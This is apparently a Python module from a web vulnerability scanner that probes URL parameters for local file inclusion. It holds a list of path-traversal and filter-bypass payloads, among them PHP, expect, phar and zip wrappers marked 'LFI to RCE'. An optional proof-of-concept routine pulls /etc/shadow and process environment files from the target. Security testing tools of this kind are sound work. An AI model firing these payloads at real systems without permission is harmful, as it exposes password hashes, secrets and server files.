import asyncio
import logging
import re
from typing import Optional, Dict, Tuple

import httpx

from src.core.scanner_base import BaseScanner, Vulnerability, Severity
from src.utils.http_utils import get_headers, resilient_request
from src.utils.url_utils import ensure_url_protocol

logger = logging.getLogger(__name__)

LFI_PAYLOADS = [
    "../../etc/passwd",
    "../etc/passwd",
    "../../../../etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "/etc/passwd",
    "/etc/shadow",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "..%255c..%255c..%255c..%255cwindows\\win.ini",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "....//....//etc/passwd",
    "..%2f..%2f..%2f%2fetc/passwd",
    "C:\\boot.ini",
    "\\..\\..\\..\\..\\boot.ini",
    "/proc/self/environ",
    "/etc/hosts",
    "/var/log/auth.log",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
    "expect://id",
    "file:///etc/passwd",
    "file:///c:/windows/system.ini",
    
    # NEW: Null Byte Termination (classic bypass for extension checks)
    "../../../../etc/passwd%00.jpg",
    "../../../../etc/passwd%00.png",
    "../../../../etc/passwd\x00.php",
    
    # 🔥 NEW: UTF-8 Overlong Encoding (bypasses some filters)
    "..%c0%ae%c0%ae%c0%ae%c0%ae/etc/passwd",  # %c0%ae = ..
    "..%c0%af..%c0%af..%c0%af/etc/passwd",    # %c0%af = /
    
    # 🔥 NEW: Triple URL Encoding
    "..%25252f..%25252f..%25252fetc%25252fpasswd",
    
    # 🔥 NEW: PHP Wrapper Bypass variations
    "php://filter/read=convert.base64-encode/resource=../config.php",
    "php://filter/read=string.rot13/resource=index.php",
    "pHp://filter/convert.base64-encode/resource=index.php",  # Case bypass
    
    # 🔥 NEW: Zip/Phar wrappers (for LFI to RCE)
    "phar://uploads/evil.jpg",
    "zip://uploads/evil.zip%23shell.php",
]


class LFIScanner(BaseScanner):
    def __init__(self, config=None, client=None):
        super().__init__(config, client)
        self.session_manager = None
        self.settings = config  # Use config as settings
        self.findings = []
        self._baseline_responses: Dict[Tuple[str, str, str], str] = {}
        self._disallowed_methods: set = set()
        self._poc_warning_emitted = False

    def reset_state(self) -> None:
        super().reset_state()
        self._baseline_responses.clear()
        self._poc_warning_emitted = False

    async def scan(self, target: str, **kwargs) -> list:
        url = target
        param_list = kwargs.get("param_list")
        logger.debug(f"[LFI] Testing {url} with params: {param_list}")
        from urllib.parse import urlparse, parse_qs
        existing_params = list(parse_qs(urlparse(url).query).keys())
        if param_list:
            params_to_test = param_list
        elif existing_params:
            params_to_test = existing_params
        else:
            params_to_test = ["file", "path"]
        payloads = LFI_PAYLOADS[:15]
        try:
            limits = getattr(self.settings, "payload_limits", {}) or {}
            limit = limits.get("lfi") or limits.get("default")
            if limit:
                limit = int(limit)
                if limit > 0:
                    payloads = payloads[:limit]
        except Exception:
            pass  # Logged above or intentional skip
        for param in params_to_test:
            initial_count = len(self.findings)
            for payload in payloads:
                await self._test_request(url, param, payload, method="GET")
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
                await self._test_request(url, param, payload, method="POST")
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
                await self._test_request(
                    url, param, payload, method="POST", json_mode=True
                )
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
        return self.findings

    async def _test_request(self, url, param, payload, method="GET", json_mode=False):
        if (url, method) in self._disallowed_methods:
            return
        poc_enabled = self._is_poc_enabled()
        headers = get_headers(session_manager=self.session_manager, deterministic=True)
        attempts = max(1, int(getattr(self.config, "max_retries", 3)))
        params = {param: payload}
        data: Optional[dict] = None
        json_data: Optional[dict] = None
        if json_mode:
            json_data = {param: payload}
        elif method == "POST":
            data = {param: payload}
        try:
            logger.debug(
                f"[LFI] Trying {method} {url} param={param} payload={payload} json={json_mode}"
            )
            request_kwargs: Dict[str, Any] = {
                "headers": headers,
            }
            if method == "GET":
                request_kwargs["params"] = params
            elif method == "POST":
                request_kwargs["params"] = None if json_mode else params
                request_kwargs["data"] = data
                request_kwargs["json"] = json_data
            else:
                return

            r: Optional[httpx.Response] = None
            if not json_mode:
                r = await self._cached_request(url, param, payload, method=method)

            if r is None and self.client is not None:
                r = await resilient_request(
                    self.client,
                    method,
                    url,
                    attempts=attempts,
                    log=logger,
                    **request_kwargs,
                )
            if r:
                logger.debug(
                    f"[LFI] Got response: status={r.status_code} length={len(r.text)}"
                )
                if r.status_code == 405:
                    self._disallowed_methods.add((url, method))
                    return
            if r:
                # 🔥 FIX Issue #2: Get baseline response for comparison
                baseline_key = (url, param, method)
                baseline_text = ""
                if baseline_key not in self._baseline_responses:
                    # Fetch baseline with neutral value
                    try:
                        baseline_kwargs = dict(request_kwargs)
                        if method == "GET":
                            baseline_kwargs["params"] = {param: "1"}
                        elif method == "POST" and not json_mode:
                            baseline_kwargs["data"] = {param: "1"}
                        elif json_mode:
                            baseline_kwargs["json"] = {param: "1"}
                        
                        baseline_r = None
                        if self.client is not None:
                            baseline_r = await resilient_request(
                                self.client, method, url, attempts=1, log=logger, **baseline_kwargs
                            )
                        if baseline_r:
                            self._baseline_responses[baseline_key] = baseline_r.text[:5000]
                    except Exception:
                        self._baseline_responses[baseline_key] = ""
                
                baseline_text = self._baseline_responses.get(baseline_key, "")
                
                # 🔥 ENHANCED LFI Detection Logic with False Positive Prevention
                confidence_score = 0
                evidence_parts = []
                
                # 🔥 FALSE POSITIVE CHECK: If response is HTML, be VERY strict
                is_html_response = (
                    r.headers.get('content-type', '').startswith('text/html') or
                    r.text.strip().startswith('<!DOCTYPE') or
                    r.text.strip().startswith('<html')
                )

                # 1) Regex-based Unix system files detection (STRICT)
                # 🔥 FIX: Compare against baseline to prevent false positives
                # /etc/passwd format: root:x:0:0:root:/root:/bin/bash
                passwd_regex = re.compile(r'^[a-z_][a-z0-9_-]*:x:\d+:\d+:[^:]*:[^:]*:[^\n]+$', re.MULTILINE)
                passwd_in_payload = passwd_regex.search(r.text)
                passwd_in_baseline = passwd_regex.search(baseline_text) if baseline_text else False
                if passwd_in_payload and not passwd_in_baseline:
                    confidence_score += 85
                    evidence_parts.append("REGEX_MATCH_PASSWD")
                elif passwd_in_payload and passwd_in_baseline:
                    evidence_parts.append("PASSWD_IN_BASELINE_SKIPPED")
                
                # /etc/shadow format: root:$6$salt$hash:...
                shadow_regex = re.compile(r'^[a-z_][a-z0-9_-]*:\$\d\$[^\:]+:\d+:', re.MULTILINE)
                shadow_in_payload = shadow_regex.search(r.text)
                shadow_in_baseline = shadow_regex.search(baseline_text) if baseline_text else False
                if shadow_in_payload and not shadow_in_baseline:
                    confidence_score += 90
                    evidence_parts.append("REGEX_MATCH_SHADOW")
                
                # Windows ini file format: [section]
                ini_regex = re.compile(r'^\[(boot loader|operating systems|fonts|extensions)\]', re.MULTILINE | re.IGNORECASE)
                ini_in_payload = ini_regex.search(r.text)
                ini_in_baseline = ini_regex.search(baseline_text) if baseline_text else False
                if ini_in_payload and not ini_in_baseline:
                    confidence_score += 80
                    evidence_parts.append("REGEX_MATCH_WINDOWS_INI")
                
                # /etc/hosts format: 127.0.0.1 localhost
                hosts_regex = re.compile(r'^127\.0\.0\.1\s+localhost', re.MULTILINE)
                hosts_in_payload = hosts_regex.search(r.text)
                hosts_in_baseline = hosts_regex.search(baseline_text) if baseline_text else False
                if hosts_in_payload and not hosts_in_baseline:
                    # Only count if NOT HTML (common in articles)
                    if not is_html_response:
                        confidence_score += 60
                        evidence_parts.append("REGEX_MATCH_HOSTS")
                
                # 🔥 PENALTY: If HTML response and only weak matches, penalize less aggressively
                if is_html_response:
                    if confidence_score > 0 and confidence_score < 80:
                        logger.debug(f"[LFI] HTML response with weak match, applying light penalty")
                        # 🔥 REDUCED from -50 to -20 to catch more real LFI
                        confidence_score = max(0, confidence_score - 20)
                        evidence_parts.append("HTML_PENALTY_APPLIED")

                # 2) Windows system files indicators (baseline-diffed; hosts handled by strict hosts_regex above)
                windows_indicators = {
                    "boot_ini": ["[boot loader]", "[operating systems]", "multi(0)"],
                    "win_ini": ["[fonts]", "[extensions]", "[mci extensions]"],
                }

                for file_type, indicators in windows_indicators.items():
                    if any(
                        indicator in r.text and (not baseline_text or indicator not in baseline_text)
                        for indicator in indicators
                    ):
                        confidence_score += 50
                        evidence_parts.append(f"WINDOWS_{file_type.upper()}_DETECTED")
                        break

                # 3) Log files indicators (baseline-diffed)
                log_indicators = [
                    "GET /",
                    "POST /",
                    "User-Agent:",
                    "Referer:",
                    "HTTP/1.1",
                    "access.log",
                ]
                if any(
                    indicator in r.text and (not baseline_text or indicator not in baseline_text)
                    for indicator in log_indicators
                ):
                    confidence_score += 40
                    evidence_parts.append("LOG_FILE_DETECTED")

                # 4) Configuration files (ignoring standard XML feeds / HTML responses)
                is_xml_feed = r.headers.get('content-type', '').startswith(('application/rss+xml', 'application/xml', 'text/xml')) or r.text.strip().startswith('<?xml')
                config_indicators = [
                    "<?php",
                    "define('DB_PASSWORD'",
                    "define(\"DB_PASSWORD\"",
                    "jdbc:mysql:",
                    "jdbc:postgresql:",
                ]
                if not is_xml_feed:
                    config_indicators.append("<?xml")

                for ind in config_indicators:
                    if ind in r.text and (not baseline_text or ind not in baseline_text):
                        confidence_score += 35
                        evidence_parts.append("CONFIG_FILE_DETECTED")
                        break

                # 5) Source code exposure
                source_indicators = [
                    "class extends",
                    "protected function",
                    "private function",
                    "public function",
                    "import java.",
                    "from django.",
                    "#include <",
                ]
                if any(indicator in r.text.lower() for indicator in source_indicators):
                    confidence_score += 30
                    evidence_parts.append("SOURCE_CODE_EXPOSED")

                # 6) File structure validation
                if payload.startswith("../") or payload.startswith("..\\"):
                    if any(
                        path_indicator in r.text
                        for path_indicator in [
                            "/etc/",
                            "/var/",
                            "/usr/",
                            "C:\\",
                            "D:\\",
                        ]
                    ):
                        confidence_score += 25
                        evidence_parts.append("PATH_TRAVERSAL_CONFIRMED")

                # Only report if confidence is high enough
                if confidence_score >= 30:  # Lowered threshold for better detection
                    severity = (
                        "High"
                        if confidence_score >= 70
                        else "Medium" if confidence_score >= 45 else "Low"
                    )
                    evidence = (
                        f"Confidence: {confidence_score}% | "
                        + " | ".join(evidence_parts)
                        + f" | Response: {r.text[:300]}"
                    )

                    finding = await self.log_result(
                        section="lfi",
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=evidence,
                        method=method,
                        severity=severity,
                        confirmed=False,
                        extra={
                            "confidence_score": confidence_score,
                            "evidence_parts": evidence_parts,
                        },
                        extra_fields={"json_mode": json_mode},
                    )

                    # Run PoC for high-confidence findings
                    if poc_enabled and confidence_score >= 60:
                        try:
                            await self._exploit_poc(
                                url, param, payload, method, headers, json_mode, finding
                            )
                        except Exception as e:
                            logger.debug(f"[LFI] PoC failed: {e}")
                        return
                    if poc_enabled:
                        try:
                            await self._exploit_poc(
                                url, param, payload, method, headers, json_mode, None
                            )
                        except Exception:
                            logger.info(
                                "[LFI] PoC execution skipped due to error with enable_poc=True"
                            )
        except httpx.RequestError as e:
            logger.error(
                f"[LFI][ERROR] Request failed for {url} param={param} payload={payload}: {e}"
            )
        except Exception as e:
            logger.error(
                f"[LFI][ERROR] Unexpected error for {url} param={param} payload={payload}: {e}"
            )

    def _is_poc_enabled(self) -> bool:
        enabled = bool(getattr(self.settings, "enable_poc", False))
        if not enabled and not self._poc_warning_emitted:
            logger.info("[LFI] PoC execution disabled via settings (enable_poc=False)")
            self._poc_warning_emitted = True
        return enabled

    async def _exploit_poc(
        self,
        url,
        param,
        payload,
        method,
        headers,
        json_mode,
        finding_ref: Optional[dict] = None,
    ) -> None:
        # PoC: Fetch another sensitive file
        if not self.client:
            return
        poc_files = ["/etc/shadow", "/proc/self/environ", "C:\\boot.ini"]
        for poc in poc_files:
            params = {param: poc}
            data: Optional[dict] = None
            json_data: Optional[dict] = None
            if json_mode:
                json_data = {param: poc}
            elif method == "POST":
                data = {param: poc}
            try:
                if method == "GET":
                    r = await self.client.get(url, params=params, headers=headers)
                elif method == "POST":
                    r = await self.client.post(
                        url,
                        params=None if json_mode else params,
                        data=data,
                        json=json_data,
                        headers=headers,
                    )
                else:
                    continue
                if r and (
                    "root:x:" in r.text or "PATH=" in r.text or "boot loader" in r.text
                ):
                    logger.warning(
                        f"[LFI][CONFIRMED][POC] Sensitive file content found in response for {url} with {poc}"
                    )
                    if finding_ref is not None:
                        finding_ref["confirmed"] = True
                    break
            except httpx.RequestError as e:
                logger.error(
                    f"[LFI] POC HTTP request failed for {url} with POC {poc}: {e}"
                )
            except Exception as e:
                logger.error(
                    f"[LFI] An unexpected error occurred during POC for {url} with POC {poc}: {e}"
                )
